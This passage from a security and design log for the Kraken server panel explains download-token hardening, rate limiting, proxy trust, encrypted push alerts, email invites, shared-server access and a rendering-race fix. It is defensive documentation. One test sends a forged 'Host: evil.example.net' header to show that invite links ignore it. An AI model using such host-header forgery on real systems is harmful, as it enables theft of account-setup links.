  mint and the redemption with the server, the user and the path *count*; the
  token itself appears in no log line, and a rejected redemption is a `Debug`
  line rather than an audit row, so an unauthenticated caller with a bad token
  cannot amplify writes into the audit table — or, at `Debug`, into the log at
  the level an operator actually reads. What that line does carry from the URL
  (the server id) is clipped to 64 characters first: it is attacker-chosen, and
  a log file is not somewhere to let a stranger write 4 KiB. The redemption row carries the
  request's **outcome** status, not an assumed 200 — a redemption the node
  could not serve is on the record with the status it got (404 for a missing
  file, 409 for a held one, 503 for an unreachable node — a 502 before #352),
  rather than as a download that never happened. It is written from a deferred call, so a
  stream that aborts mid-way is recorded rather than unwound past, and the
  append runs on a `context.WithoutCancel` copy of the request context (with a
  deadline of its own): the rows most worth having are the ones where the
  client hung up first, and on the request context the store would drop
  exactly those.

Three things the browser-side change forced, all of which touch the
already-shipped session-authenticated routes too:

- **A failed download must not arrive as a file.** Both stream handlers used to
  set `Content-Type` and `Content-Disposition: attachment` *before* the first
  chunk came back from the Agent. `writeError` cannot unset them, so a stream
  that failed on its first `Recv` sent its JSON 502 under the attachment
  header. With a `fetch` in front that was invisible; with a real anchor
  navigation the browser saves it — a 40-byte "saves.zip" holding an error
  message, and nothing on screen to say so, because no JS is watching a
  navigation's outcome. `streamChunks` now reads the first chunk as a
  lookahead and only then commits headers. A failure *after* the first chunk
  has no status left to change, so it aborts the connection
  (`http.ErrAbortHandler`, which chi's Recoverer re-panics by design) and
  logs a `download truncated mid-stream` warning: returning normally would let
  net/http finish the chunked response and hand the operator half a save file
  as a completed download. That was, at first, detection by connection reset
  alone; **#324** added the positive form (see below).
- **Content-Disposition filenames are sanitised on both halves.** The zip's
  name now comes from a path segment — a folder name anyone with
  `server.files.write` or SFTP chose — rather than from the server record.
  C0/C1 controls and the Unicode bidi overrides (U+200E/F, U+061C,
  U+202A–U+202E, U+2066–U+2069) are dropped, so a name cannot render reversed
  in a save prompt; the `filename=` parameter is ASCII-only, and the real name
  rides in a percent-encoded RFC 5987 `filename*=` that escapes every
  non-ASCII byte.
- **Every JSON request body is capped** at 4 MiB (`maxJSONBody`, applied inside
  `decodeJSON`). The Panel had no `http.MaxBytesReader` anywhere, so any
  authenticated caller could pin arbitrary Panel memory with one request —
  `json.Decoder` reads until the body ends. The cap is sized off the largest
  legitimate body (the in-browser editor saving a 1 MiB file, JSON-escaped).
  A download token additionally caps its path set at 256 paths of 4096 bytes,
  since a mint holds that set in memory for 60 seconds.

The browser has **no Blob fallback**. One was written, then removed: the Panel
embeds this bundle with `//go:embed`, so a UI that knows the mint route is by
construction served by a Panel that has it, and the version skew a fallback
guards against cannot occur. Keeping it would have meant a real refusal (no
permission, server gone, node unreachable) silently triggering a second,
buffering request instead of being shown. The dead `downloadFileRaw` /
`downloadFilesZip` client helpers went with it.

**What it does not protect against.** The URL — token included — sits in the
browser's history, and on some platforms in the download manager's record, for
as long as the browser keeps it. Anyone with the victim's browser profile can
read it there. What they get is nothing: by then the token has been redeemed
(deleted) and, failing that, has expired within the minute. The same URL can
also be shoulder-surfed or captured by anything sitting between browser and
Panel that a plain-HTTP LAN deployment already exposes (the session Bearer is
equally exposed there, and is the far better prize). It is not a bearer token
for the session, a server, or the file tree — only for one download of one path
set that the holder had permission to take anyway.

Covered by `TestDownloadTokenRegistrySingleUse`,
`TestDownloadTokenRegistryExpiryAndUnknown`,
`TestDownloadTokenRegistrySweepsExpired`, `TestCanonicalFilePath`,
`TestDownloadTokenMintRequiresFilesReadPermission`,
`TestDownloadTokenMintRejectsBadPaths`,
`TestDownloadTokenStreamsOnceThenIsGone`, `TestDownloadTokenStreamsZip`,
`TestDownloadTokenExpiredIsRejected`, `TestDownloadTokenIsBoundToItsServer`,
`TestDownloadTokenRejectsPathAndRouteWidening`,
`TestDownloadTokenRevalidatesTheMintingUser`,
`TestDownloadTokenRejectedAfterServerIsReOwned`,
`TestFilesRawWithoutTokenIsUnchanged`,
`TestDownloadTokenAuditsMintAndRedemption`,
`TestDownloadTokenAuditsTheOutcomeNotTheIntent`,
`TestDownloadFailureDoesNotArriveAsAFile`,
`TestDownloadFilenameIsSanitised`, `TestStreamChunksWholePayload`,
`TestStreamChunksFirstChunkFailure`,
`TestStreamChunksAbortsOnMidStreamFailure` and
`TestAuditAppendOutlivesACancelledRequest` (`internal/panel/api`), plus
`web/src/lib/depth.download.test.ts` for the browser's side.

## Download-token hardening (2026-09-16)

The four follow-ups the tokenised-download review deferred (**#324**), shipped
together. Nothing here changes what a token is; it closes the gaps around it.

**Announced length, and no resume on offer.** `FileChunk` gained an
`int64 size`, which the Agent's `DownloadFile` sets on the **first chunk only**
from a `StatFile` taken before the first byte goes out (0 means "unknown", and
`DownloadFiles` — the zip — leaves it 0, because an archive's size is not known
until it has been written). The Panel turns a non-zero size into
`Content-Length`, so a truncated transfer is something the browser can *detect*
rather than something it reports as a finished download. The announcement is a
promise the Agent keeps, and the two ways a live file can break it are not the
same failure. A file that **grew** since the stat — a running server appending
to the log or save being downloaded, which is the ordinary case — is cut off at
exactly the announced length and the stream ends cleanly: the download is a
consistent prefix, which is all `Content-Length` promised. A file that
**shrank** hits EOF short, cannot deliver what was announced, and fails the RPC
so the Panel aborts the connection. A **zero-byte** file announces nothing:
size 0 is indistinguishable from "unknown", so an empty file streams with no
`Content-Length`, exactly as an older Agent's stream does — an honest empty 200
either way. The Panel refuses over-delivery too: once `Content-Length` is out,
net/http drops the excess and answers `http.ErrContentLength`, which the stream
loop treats as a torn connection rather than as a client that hung up — read the
other way, a browser would save exactly N bytes as a completed download, which
is the failure this whole feature exists to remove. The zip route hardcodes size
0 rather than forwarding the field, so no future Agent can turn it into a length
nothing enforces. An Agent older than the field sends 0 throughout and the Panel
behaves precisely as it did before, so **Agents roll out before Panels** but
nothing breaks if they do not. Both stream routes also send
`Accept-Ranges: none`: resume is structurally impossible on a single-use token
(the second request would 401), and a browser told nothing may offer the
operator a resume that cannot work. Range requests are not implemented and are
not planned; "click again" is the resume story.

**The grant dies with its session.** Covered in the bullet above: the grant
carries the digest of the minting session and the redemption refuses when that
session is no longer on record, so the ≤60-second window after a logout or an
admin session revocation is closed. No migration: sessions are already stored
by digest, so `SessionExistsByHash` is the lookup `GetSession` does without the
token. Expiry is decided in Go against the **Panel's** clock rather than with
`expires_at > now()` in SQL, matching `GetSession` and the memory store: a
database whose clock ran ahead would otherwise make a session the UI is happily
accepting "gone" at redemption, and every download would 401 with only a Debug
line to explain it.

**One auth chain, spelled once.** The two GET download routes previously
re-stated the authenticated group's middleware by hand, so anything added to
that group would silently not apply to them. Both now end up in one `gatedChain`
— audit, first-run password gate, `server.files.read`, in the group's own order
— reached either through `tokenOrSession` (the raw route, which answers to a
redeemed `?token=` or the ordinary Bearer session) or `tokenOnly` (the GET zip
route, whose paths exist nowhere but a grant). The route handlers are registered
unchanged behind it. The token branch still consults no Authorization header at
all, still rewrites the query from the grant, and still audits the real outcome
from a deferred, `WithoutCancel` append — including the verb: a redemption that
the password gate or an unreachable node refuses is recorded as *refused*, not
as a download that never happened.

**Rate limits on what an anonymous caller can reach.** The Panel had no limiter
anywhere. It has one now (`internal/panel/api/ratelimit.go`, a token bucket on
`golang.org/x/time/rate` over a swept, capped per-client table — no new
dependency and no background goroutine): **download-token redemption** at 30/min
with a burst of 10, and `POST /auth/login` at 20/min with a burst of 20.
`KRAKEN_RATE_LIMITS=off` disables both, logged loudly at startup, for an edge
that already does this.

The download limit sits on the **token branch**, not on the route: a
session-authenticated download is not what the limit is for, and an operator
must not be refused for sharing a NAT address with somebody probing tokens. The
login numbers are deliberately generous for the same reason — locking a team out
of their own Panel is a worse failure than the guessing being slowed. Refusals
are a 429 in the ordinary JSON error envelope with `Retry-After`, and a refused
request does not consume future capacity.

**Keys are per client, and the client is resolved once.** IPv4 is keyed per
address; **IPv6 is aggregated to the /64**, because a single subscriber is
routinely delegated a whole /64 and per-address keying would hand one attacker
2^64 independent buckets. The table is swept for idle entries and, at its cap,
evicted down to a watermark so the eviction sort amortises rather than running
on every later admission; entries that cannot make a request right now are
passed over, so filling the table is not a way to buy back a spent bucket
(that protection yields to the cap if every candidate is spent — a bounded table
is the point).

**Trusted proxies (`KRAKEN_TRUSTED_PROXIES`).** `clientIP` is now one function
used by the audit log, the `/setup/*` internal-network gate and both limiters,
so they cannot disagree about who called. With the list empty — the default —
it is the real TCP peer and no forwarding header is believed, exactly as before.
That default is wrong for the reference deployment, though, and not in the
direction the old comment assumed: behind a reverse proxy or a Cloudflare
Tunnel the peer is the *proxy* on every request, so every audit row records the
proxy and both limiters collapse into a single shared bucket that one stranger
can exhaust for everybody. With the proxy's CIDR named, the Panel takes the
**rightmost** `X-Forwarded-For` hop that is not itself trusted — rightmost
because the list is appended hop by hop, and only what a trusted proxy appended
can be believed. That is the only header consulted. `CF-Connecting-IP` looks
more direct and is not: only Cloudflare sets it, Caddy/nginx/Traefik pass a
client-supplied one through untouched, and nothing in a request says which of
them is in front — so believing it from any trusted proxy would hand an
internet client its own `clientIP`, and with it `requireInternal`, both
limiters and every audit row. Cloudflare appends to `X-Forwarded-For` too, so
the reference deployment needs nothing else.

An unparseable entry in `KRAKEN_TRUSTED_PROXIES` is a **startup error**, not a
warning. A typo that silently emptied the list would leave the Panel running
with `/setup/*` seeing the tunnel's loopback for the entire internet and both
limiters back in one shared bucket — a misconfiguration that looks like a
working Panel. (`KRAKEN_SETUP_ALLOWED_CIDRS` keeps its skip-and-warn behaviour:
that list fails closed, so a dropped entry denies access rather than granting
it.)

This also **tightens** `/setup/*`: a Panel behind a co-located tunnel otherwise
sees `127.0.0.1` for the entire public internet.

**Visibility.** Rejected redemptions log at Debug (an unauthenticated caller
chooses when they are written), so they are also counted:
`kraken_download_tokens_rejected_total`, plus `kraken_rate_limited_total` per
limiter, give an operator the signal without turning the log level down —
and `KRAKEN_LOG_LEVEL=debug` is there for when they want to. A 429'd login never
reaches the handler that audits a failed attempt, so the limiter writes that row
itself, once per client per window rather than once per request.

**Upload bodies are capped too** (found in the same pass). `ParseMultipartForm`'s
argument is only the in-memory threshold — everything past it spills to temp
files, unbounded — so `handleUploadFiles` now wraps the body in
`http.MaxBytesReader` at 64 MiB plus a megabyte of multipart framing and answers
413 past it. Without it one authenticated request could fill the Panel's disk.

**Agent errors name the logical path, never the host one.** The Agent's
single-file operations share one `statLocal`, whose message is built from the
`/data`-relative path the caller asked for. An `*os.PathError` carries the
RESOLVED host path, and the Panel hands an Agent error to the client verbatim,
so returning it unchanged would teach anyone holding `server.files.read` where a
node keeps its storage. What is kept is the distinction — `not found` and
`permission denied` stay separate answers, and anything else is reported by its
underlying syscall error rather than the `PathError` wrapper. Since #352 the
mutating operations (mkdir, write, delete, move, copy, zip) and a restore render
their failures the same way — they had passed the `PathError`/`LinkError`
through, host path and all — while keeping the OS cause reachable underneath,
so the Agent's gRPC interceptor can still tell a missing file (404) from a
locked one (409).

Covered by `TestStatErrorsDoNotLeakTheHostPath`,
`TestMutatingFileOpErrorsDoNotLeakTheHostPath` and
`TestScrubbedKeepsTheChainButNotTheHostPath` (`internal/agent`),
`TestDownloadFileAnnouncesItsSizeOnTheFirstChunkOnly`,
`TestDownloadFilesZipAnnouncesNoSize`, `TestDownloadFileTruncatesAFileThatGrew`
and `TestDownloadFileFailsWhenTheFileShrank` (`internal/agent`), and
`TestStreamChunksSetsContentLengthFromTheAnnouncedSize`,
`TestStreamChunksOmitsContentLengthWhenSizeIsUnknown`,
`TestStreamChunksAbortsWhenAStreamOverrunsItsContentLength`,
`TestDownloadAnnouncesLengthAndRefusesRanges`,
`TestDownloadTokenDiesWithItsSession`,
`TestDownloadTokenAuditsARefusalAsRefused`,
`TestDownloadRedemptionIsRateLimited`, `TestOnlyTokenRedemptionIsRateLimited`,
`TestRateLimitsOffSwitch`, `TestLoginRateLimitLeavesANormalSignInAlone`,
`TestLoginRateLimitLeavesOneAuditRow`, `TestUploadBodyIsCapped`,
the `TestClientIP*` set (including
`TestClientIPNeverBelievesCloudflareHeader`,
`TestClientIPFallsBackWhenAHopIsGarbage` and
`TestTrustedProxyMatchesAnIPv4MappedPeer`),
`TestClipForLogCutsOnARuneBoundary`,
`TestLoadRejectsAnUnparseableTrustedProxy`,
`TestLoadDoesNotRejectAnUnparseableSetupCIDR` (`internal/panel/config`),
`TestRateLimiterKeysOnTheResolvedClientBehindAProxy`,
`TestRateLimiterAdmitsTheBurstThenRefuses`,
`TestRateLimiterRecoversAfterTheWindow`, `TestRateLimiterIsolatesClients`,
`TestRateLimiterAggregatesIPv6ToTheRoutedPrefix`,
`TestRateLimiterSweepsIdleEntries`, `TestRateLimiterEvictsDownToTheWatermark`,
`TestRateLimiterEvictionKeepsAPenalisedClient`,
`TestRateLimiterDisabledAdmitsEverything` and
`TestRateLimiterMiddlewareAnswers429WithRetryAfter` (`internal/panel/api`),
alongside every test the original feature shipped with, which still passes
unchanged.

## Login rate limiting without a client address (2026-09-17)

Found rolling 0.52.0 onto the live Panel (**#327**). The per-IP limiters added
in the download-token pass assume the Panel, or a trusted proxy in front of it,
can see the caller. **On Docker Desktop it cannot.** Every connection to a
published port arrives with its source rewritten to the VM gateway
`192.168.65.1` — including the connections Nginx Proxy Manager's own published
80/443 carry — so NPM appends the gateway to `X-Forwarded-For`, the Panel's
rightmost-untrusted walk correctly resolves every visitor to `192.168.65.1`, and
nothing downstream can recover the real address. The login limiter was then one
shared bucket for the whole internet: twenty failed attempts from anyone locked
every operator out for a minute, with no protective value whatever. The only
advice that worked was `KRAKEN_RATE_LIMITS=off`, which threw away the
token-redemption limiter as well.

**A per-username login limiter, which needs no address.** Keyed on the submitted
username, normalised (trimmed, lower-cased) and capped at 128 bytes so a key an
unauthenticated caller chose cannot grow the table's memory without bound. Ten
failures a minute, burst ten. It **counts failures only**: a request is measured
against the budget without spending it, and only a wrong password takes a token,
so the person who knows their password is never refused for what a stranger did
with their username. It is applied to **every submitted username, known to the
store or not** — a 429 that came back only for real accounts would answer "does
this account exist?" for anyone willing to ask eleven times, undoing the
dummy-verify timing equalisation that has guarded login enumeration since the
first audit.

**`POST /auth/change-password` spends the same budget**, keyed on the
authenticated user, when the *current* password is wrong. That route verifies a
password exactly as login does; leaving it outside the bucket would have made a
stolen session the unthrottled way around the login limiter. The cost is
accepted and documented: ten fumbles there refuse that account's sign-in for the
rest of the minute.

**`KRAKEN_RATE_LIMIT_IP_SKIP`** exempts a resolved client address from the
**per-address** limiters — validated as CIDRs like `KRAKEN_TRUSTED_PROXIES`, and
a startup error when an entry does not parse. It is deliberately not a trust
list: it takes an address out of a *limit*, where `KRAKEN_TRUSTED_PROXIES`
decides whose `X-Forwarded-For` is *believed*. Trusting the Docker Desktop
gateway would hand header-forging to everyone who can reach a published port;
exempting it gives away only a rate limit that was refusing everybody anyway,
and the per-username limiter — which the skip list does not reach — still caps
guessing at ten a minute per account.

**`KRAKEN_RATE_LIMITS` is now `all` | `login` | `downloads` | `off`** (`on`
kept as the alias of `all`), so the redemption limiter can stay on while the
login side is loosened, or the reverse. **An unrecognised value is a startup
error** rather than a guess: each value is a deliberate posture, and a typo must
not read as one of them.

**The Panel now names the situation.** With no trusted proxy configured, if the
first twenty audited requests all resolve to the same private, loopback or
link-local address, it logs one Warn naming that address and pointing at the
reverse-proxy page. Once per process, disarmed as soon as two distinct callers
are seen, and suppressed for an address already in the skip list. The Warn
states the observation and **both** readings rather than asserting the NAT: a
single admin on the LAN, or on a localhost dev Panel, produces the same twenty
samples, and telling them to trust a proxy network that does not exist would be
a misconfiguration talked into existence by a log line.

**Audit rows keep the forwarded chain when, and only when, the resolved address
identifies nobody** — a private/gateway address, or one in the skip list. The
new `forwarded_for` field carries the raw `X-Forwarded-For` as received,
stripped of control characters and capped at 256 bytes on a rune boundary. It is
**untrusted by construction**: nothing resolves to it, limits on it or gates on
it, and both the audit surface and the wiki label it forensics rather than
proof. It rides in the existing `audit_log.data` JSONB, so no migration was
needed. Behind Cloudflare → NPM → Docker Desktop it is the only place the
visitor's true address survives.

Covered by `TestLoginLimiterThrottlesTheEleventhFailureForOneUsername`,
`TestLoginLimiterChargesFailuresOnly`,
`TestLoginLimiterThrottlesUnknownUsernamesIdentically`,
`TestLoginLimiterNormalisesTheUsernameKey`,
`TestLoginPerIPLimiterStillRefusesABurstFromOneAddress`,
`TestRateLimitIPSkipBypassesThePerIPLimiterOnly`,
`TestRateLimitsDownloadsModeLeavesLoginUnlimited`,
`TestRateLimitsLoginModeKeepsThePerUsernameLimiter`,
`TestRateLimitsOffLeavesTheUsernameLimiterOff`,
`TestChangePasswordSharesTheLoginFailureBudget`,
`TestLoginLimiterRefusalIsTheOrdinaryErrorEnvelope`,
`TestRateLimiterPeekMeasuresWithoutSpending`,
`TestUsernameLimiterKeysOnTheRawString`,
`TestForwardedChainIsRecordedOnlyWhenTheSourceIdentifiesNobody`,
`TestForwardedChainIsBoundedAndPrintable`,
`TestAuditRowCarriesTheForwardedChain`, the `TestNATDetector*` set and
`TestNATWarningIsLoggedOnceAndSuppressedForAnExemptAddress`
(`internal/panel/api`), plus
`TestRateLimitModesEnableExactlyTheirOwnLimiters`,
`TestLoadRefusesAnUnknownRateLimitMode` and
`TestLoadRejectsAnUnparseableRateLimitSkipEntry`
(`internal/panel/config`).

## Push alerts (2026-10-09)

The iOS companion's push alerts (**#348**; the wire contract is
`docs/design/push-alerts.md`) are the one Kraken feature that talks to a service
outside the operator's network: the Panel hands each alert to the **Kraken push
relay**, which holds the APNs signing key a GPL Panel cannot ship and forwards
to Apple. The relay is **off by default** (`KRAKEN_PUSH_RELAY_URL` unset); a
Panel without it loses alerts and nothing else. Everything below is about what
crosses that boundary and who can steer it.

- **End-to-end encryption to the device.** Each alert is sealed with **HPKE**
  (RFC 9180, base mode) — DHKEM(X25519, HKDF-SHA256) / HKDF-SHA256 /
  ChaCha20-Poly1305, `info` = `kraken-push-v1`, no AAD — to the device's own
  X25519 public key, one seal per device per alert (`internal/panel/push`, Go's
  stdlib `crypto/hpke`; CryptoKit on the phone). The **device private key is
  generated on the phone and never leaves it**; the Panel holds only the public
  half, which it refuses at registration unless it is a usable X25519 point
  (`push.ValidatePublicKey` — a small-order point would make every seal fail).
- **What the relay sees:** the device's APNs token and environment, the
  ciphertext, the Panel's random install id (`X-Kraken-Panel-Id`, minted once
  per datastore), the time and size of each alert, and the Panel's source
  address. **What it cannot see:** anything inside the envelope — the class, the
  event, server and node names and ids, the sentence, the user. The phone's
  Notification Service Extension decrypts and renders; a failed decryption shows
  a generic "Kraken alert".
- **The APNs token is sealed at rest** with the Panel's secrets key
  (AES-256-GCM, `enc:v1:` marker, as in "Encryption at rest"): with a relay that
  does not authenticate its callers, a token plus the public key is all it takes
  to put an alert on a phone. The token and the key are **never returned by the
  API, logged, or written to the audit log**; neither is an envelope.
- **RBAC at send time.** Every alert is evaluated per device when it is sent: a
  server alert needs `server.view` and the API's own ownership rule
  (`store.MayAccessServer`, shared by the middleware and the dispatcher so they
  cannot disagree), a node alert needs `node.view`, and a **disabled user gets
  nothing** whatever their devices say (a registration can race the disable
  that revoked the rest). Users and roles are read per event, so a demotion
  applies to the very next alert.
- **Revocation paths.** Sign-out with `device_id` revokes the caller's own
  registration of that install; `DELETE /devices/{id}` revokes the caller's
  device, and an administrator with `user.manage` revokes another user's with
  `?user=<id>`; disabling a user deletes every device they registered, and
  deleting a user cascades. A device whose token the relay reports dead
  (`410`) is skipped until the phone registers again — the mark is made only
  against the token that was sent, so a fresh registration is never silenced.
- **No takeover across accounts.** Devices are keyed by **(user, install id)**.
  Install ids are not secret — they are audit targets — so a second account
  registering a known id gets a row of its own and cannot re-point or silence
  the first user's phone. Rules (`PATCH /devices/{id}/rules`) are changeable
  only by the device's owner; a mute may name only a server the caller can
  view, and the refusal reads the same for a server that does not exist, so the
  mute list cannot probe server ids.
- **Audit.** One entry per alert per device — actor `system`, target the
  device, the relay's HTTP status — `push.sent`, `push.failed` (a non-retryable
  refusal or a dead token) or `push.dropped` (out of time), naming the event,
  the object and the device's user. No token, key or envelope.
- **Relay authentication** is optional and the relay's decision: with
  `KRAKEN_PUSH_RELAY_TOKEN` set the Panel sends `Authorization: Bearer <token>`
  on every request. The token is never logged, and the Panel **warns at
  startup** when it would cross the network in the clear — a plain `http://`
  relay URL to a host that is not loopback or a private address (a host name is
  never assumed private). Redirects from the relay are refused rather than
  followed, so a relay cannot bounce the install id and token to another host.
- **Bounded by time.** A delivery is retried (1s, 3s, 9s, 27s, then every 30s)
  and dropped once it is two minutes old; nothing is queued for later.

**Residual risks, stated plainly.** The relay learns **alert volume and
timing** per Panel and per device token — when a fleet is in trouble, and
roughly how much — even though it cannot read a single alert. A **compromised
Panel can send its registered devices any alert it likes**, since it holds their
public keys and tokens; the end-to-end encryption protects alerts from the
relay, not from the Panel that writes them. And the feature **depends on the
relay being up**: an alert the relay cannot take within two minutes is dropped
(and audited as such), so push is a convenience, never the only place an
operator should learn that something failed.

Covered by `internal/panel/push` (seal/open round trips and the published test
vector, the relay client's retry, drop, `410` and redirect paths),
`internal/panel/alerts` (`TestDispatchRBACAtSendTime`,
`TestDispatchSkipsDisabledUsers`, `TestDispatchSkipsADeadToken`,
`TestDispatchTokenDeadMarksOnlyTheSentToken`,
`TestDispatchOutcomesMarkTheDeviceAndTheAudit`), `internal/panel/api`
(`TestRegisterSameIDForAnotherUserLeavesTheFirstAlone`,
`TestPatchDeviceRules`, `TestDeleteDevice`, `TestLogoutRevokesTheDevice`,
`TestDisablingOrDeletingAUserRevokesTheirDevices`,
`TestDeviceRegistrationIsAuditedWithoutTheToken`,
`TestPushPipelineEndToEnd`), `internal/panel/store/postgres`
(`TestPostgresDeviceTokenEncryptionAtRest`) and `cmd/panel`
(`TestInsecureRelayToken`, `TestBuildAlertsLogsTheRelayHostOnly`), and by the
end-to-end drill on the fake-live stack recorded in the phase 5 PR.

## Outbound email and account invites (2026-10-17)

Issue #451; shipped as #452 (the mailer), #453 (invites), #454 (the web side)
and the docs PR that closes it. The Panel can now send email through an
operator-configured SMTP relay, and uses it for one thing: inviting a person
to an account with a one-time link that lets them choose their own password.

**What the relay gets.** `internal/panel/mail`, the standard library's
`net/smtp`. Three modes: `starttls` (default; the upgrade is *required* — a
relay that does not offer STARTTLS is refused, never spoken to in the clear),
`tls` (implicit), `none` (own-network relays only; PLAIN and LOGIN refuse to
send a password over it unless the relay is this host, net/smtp's own rule for
PLAIN matched for LOGIN). Certificates verify against the system roots with
TLS 1.2 minimum, and there is no skip switch; the `RootCAs` field exists so a
test can present a self-signed relay. Every header value is refused if it
holds CR or LF (`mail.Config.Validate`, `noLineBreaks`), so a display name or
subject cannot inject a header. The relay password is sealed at rest with the
other reversible secrets (`postgres.SaveSettings`), and the settings view never
returns it (`handlers_dns.go`, `settingsView`; `TestSettings_SMTP_RoundTripNeverEchoesPassword`).

**The public address.** Every link the Panel writes into email is built from
`KRAKEN_PUBLIC_URL` or the stored `public_url`, validated by one function
(`config.NormalizePublicURL`: absolute http(s), optional path prefix, no
query, fragment or userinfo). **The request's `Host` header is never used**:
behind a proxy it is whatever the caller sent, and a password-setting link
built from it is the textbook host-header injection.
`TestInvite_LinkIgnoresRequestHost` sends the create request with
`Host: evil.example.net` and reads the link out of the captured email.

**The invite token.** 32 bytes from `crypto/rand`, base64url, carried in the
path of `/invite/{token}`, stored only as its SHA-256 digest
(`user_invites.token_hash`, `store.HashToken`), 24 hours, single use. The
consume is one `UPDATE … WHERE token_hash=$1 AND sent_at IS NOT NULL AND
consumed_at IS NULL AND revoked_at IS NULL AND expires_at > $2`, so two
redemptions racing cannot both succeed (`TestInvites_ConsumeIsSingleShot`
runs sixteen at once against the memory store). A row whose send failed keeps
`sent_at` NULL and is never redeemable. One open invite per user is a partial
unique index; a resend revokes before it inserts. Disabling the user revokes;
deleting the user cascades. Accepting ends every other session of the account
(`SessionStore.DeleteSessionsByUser`) before minting the one it answers with.

**The two unauthenticated routes.** `GET /invites/{token}` and
`POST /invites/{token}/accept` carry no session — the token is the whole
authority, as with download tokens — and are limited per client address by
the `invite_redeem` limiter at the download budget (30/min, burst 10), under
the same `downloads` switch. Every failure — unknown, expired, used, revoked,
the account disabled or gone — answers the same 404 with the same sentence
(`liveInvite`). A guessed-link flood leaves one audit row per address per
window through the limiter's first-trip hook.

**The token appears nowhere the Panel keeps.** An audit row records the
request path, and on these routes the path *is* the token, so the rows for
`invite.accepted` and the limiter's trip are written through
`withoutInviteToken`, which substitutes the route pattern.
`TestInvite_Lifecycle` reads the whole audit log back and asserts the token is
not in it, then reads the store row and asserts it holds a 64-hex digest that
is not the token. Refusals are `Debug` log lines; the Panel logs the invitee's
username on acceptance and never the link.

**Outbound-mail budget.** Every message — a test, an invite — spends from one
Panel-wide limiter, `mail_send`, 10/min burst 10. It is not a limit on any
caller: it bounds what a hijacked administrator session (or a careless one)
can do to the operator's domain reputation with the relay. On under
`KRAKEN_RATE_LIMITS=all` only.

**Residual risks, accepted.**

- An `http://` public address puts the token on the wire in the clear for
  the one request that redeems it. The UI says so in the caution colour when
  the address is saved; the Panel does not refuse it, because a LAN-only
  Panel with no certificate is a real deployment.
- The email itself is as private as the recipient's mailbox and the relay's
  logs. A 24-hour, single-use token is the mitigation; a shorter window
  would turn an invite into a race against the recipient's inbox.
- Self-service password reset by email is deliberately *not* built: it has
  an enumeration and timing surface of its own ("anyone can make the Panel
  send mail about any address") that an administrator-initiated invite does
  not, and it would need the response-time floor gnzb's forgot-password form
  carries. Tracked as a possible follow-up on #451.

## Shared servers (2026-10-21)

Issue #146; shipped as #457 (the Panel), #459 (the web side) and the docs PR
that closes it. Until now a server was reached by its owner or by a role
holding `server.any`, and nothing in between. A Read-only user could never see
a server at all: they own nothing, and they cannot create one.

**The rule.** `store.MayAccessServer(user, role, ownerID, granted)`: a role
with `server.any` reaches every server; anyone else reaches the servers they
own and the servers granted to them. `granted` is a lookup the rule calls only
when ownership and `server.any` have not already settled the answer, so owners
and administrators cost nothing extra. **A grant is visibility only.** Every
route keeps its own permission gate (`requirePermission`), so a Read-only
grantee gets `server.view` and `server.console.read` on that server and nothing
else. A grant never adds a permission the role lacks. One rule covers every
reader:
- the API middleware (`mayAccessServer`)
- the server list, which reads the caller's grants once
  (`ServerIDsGrantedTo`) instead of once per server
- the console/stats WebSocket, which had its own inline copy of the old rule
  and could have missed this change (#422 item 1)
- the push-alert dispatcher, which reads a server's grants once per event at
  send time

A grant lookup that errors grants nothing.

**Who changes it.** Granting and revoking: the server's owner, or a role
holding both `server.any` and `user.manage` (`mayManageAccess`). Transfer: the
second group only (`PUT /servers/{id}/owner`, gated on both permissions at the
route). Someone who cannot reach the server gets **404** on every access route,
as on every other server route. Someone who can reach it but not manage it gets
**403**: they already know it exists. The access view gives a non-manager the
owner's name and nothing else. The candidate list (id, username, role name) goes
only to those who may manage, which reaches an Operator owner who otherwise
cannot list users. That disclosure is deliberate: you cannot share with someone
you cannot name.

**Ownership got its own column.** Every writer of a server rewrites the whole
`data` JSONB document. An owner kept there could be put back by any stale copy
written after a transfer, quietly returning a server to someone it was taken
from. Migration 00011 moves it to `servers.owner_id`
(`REFERENCES users ON DELETE SET NULL`), backfilled from the document. An owner
id that names no existing user stays NULL, which is what it already meant.
`UpdateServer` no longer writes it in either store; `SetServerOwner` is its only
writer after create. This is the same reasoning as the build-check columns
(00008). Regression tests: `TestServerOwnershipAndGrants` (memory) and
`TestPostgresServerOwnershipAndGrants` (Postgres) write a stale copy after a
transfer and assert the transfer stands. `TestOwnerBackfill_Integration`
upgrades a 00010 database with an owned, an orphaned and a legacy server.

**Grants cannot outlive their ends.** `server_grants` cascades on both its
server and its user. `granted_by` is a plain reference, so deleting whoever
made a grant leaves the grant. Deleting a user also clears them as owner. An
ownerless server is reachable only through `server.any` and its grants until
an administrator transfers it.

**Audited.** `server.grant:<user>`, `server.revoke:<user>`,
`server.transfer:<user>`, with the server as the target.

**Tests.** `TestServerGrantReachAndRole` covers the owner, a Read-only grantee,
an Operator grantee, a stranger and an admin, across read, list, power, the
console WebSocket and revoke. `TestServerAccessManageRights` covers who may
share and what each caller sees. `TestServerTransfer` covers transfer and
deletion of owner and grantee. `TestDispatchReachesGrantees` covers alerts. A
mutation check (grants switched off in the rule) fails all four.

**Residual risks, accepted.**

- An Operator owner can see the usernames and role names of every account a
  share could go to. Sharing needs a name to share with; a typed username
  would disclose the same thing one guess at a time.
- The web drill-in still offers a few controls a grantee's role cannot use:
  console input, kick, settings apply, DNS/forwards, SFTP controls. The Panel
  refuses each one; the UI gating is tracked as #458.

## Share links + dependency sweep (2026-11-19)

Full pass on `main` at 0.71.0, after server share links shipped (#476–#481):
the first anonymous surface that renders server data and makes outbound
fetches. The share-link code had an adversarial read of its own; the rest of
the tree went through the scanner stack and spot checks of everything shipped
since the last audit (outbound mail, invites, shared servers, the Windrose
roster, the AASA endpoint).

### Fixed this pass

**Concurrent card renders shared non-thread-safe font faces (CWE-362) — MEDIUM.**
`fontSet.face` cached one `opentype.Face` per font and size and handed it to
every render, but an x/image `font.Face` is not safe for concurrent use (it
keeps a glyph buffer, a rasterizer and a mask). `GET /s/{token}/card.png`
draws a card on every cache miss with nothing serialising it, so two misses at
once — a chat's unfurler and its image proxy, two links, or anyone holding a
posted link sending requests in parallel — raced inside the rasterizer:
garbled glyphs at best, a panic or memory corruption at worst, reachable
without an account. `TestRenderPNGConcurrent` reproduced it under `-race`
(the race is in `sfnt.(*Font).LoadGlyph` via `opentype.(*Face).Glyph`).

**Fix:** drawing runs under a package mutex (`drawMu`); the PNG encode, which
touches no face, stays outside it. `PNGCache.GetOrRender` puts a singleflight
in front, so a burst for one card draws it once rather than queueing a draw
per request. The shared render also detaches from the requesting client's
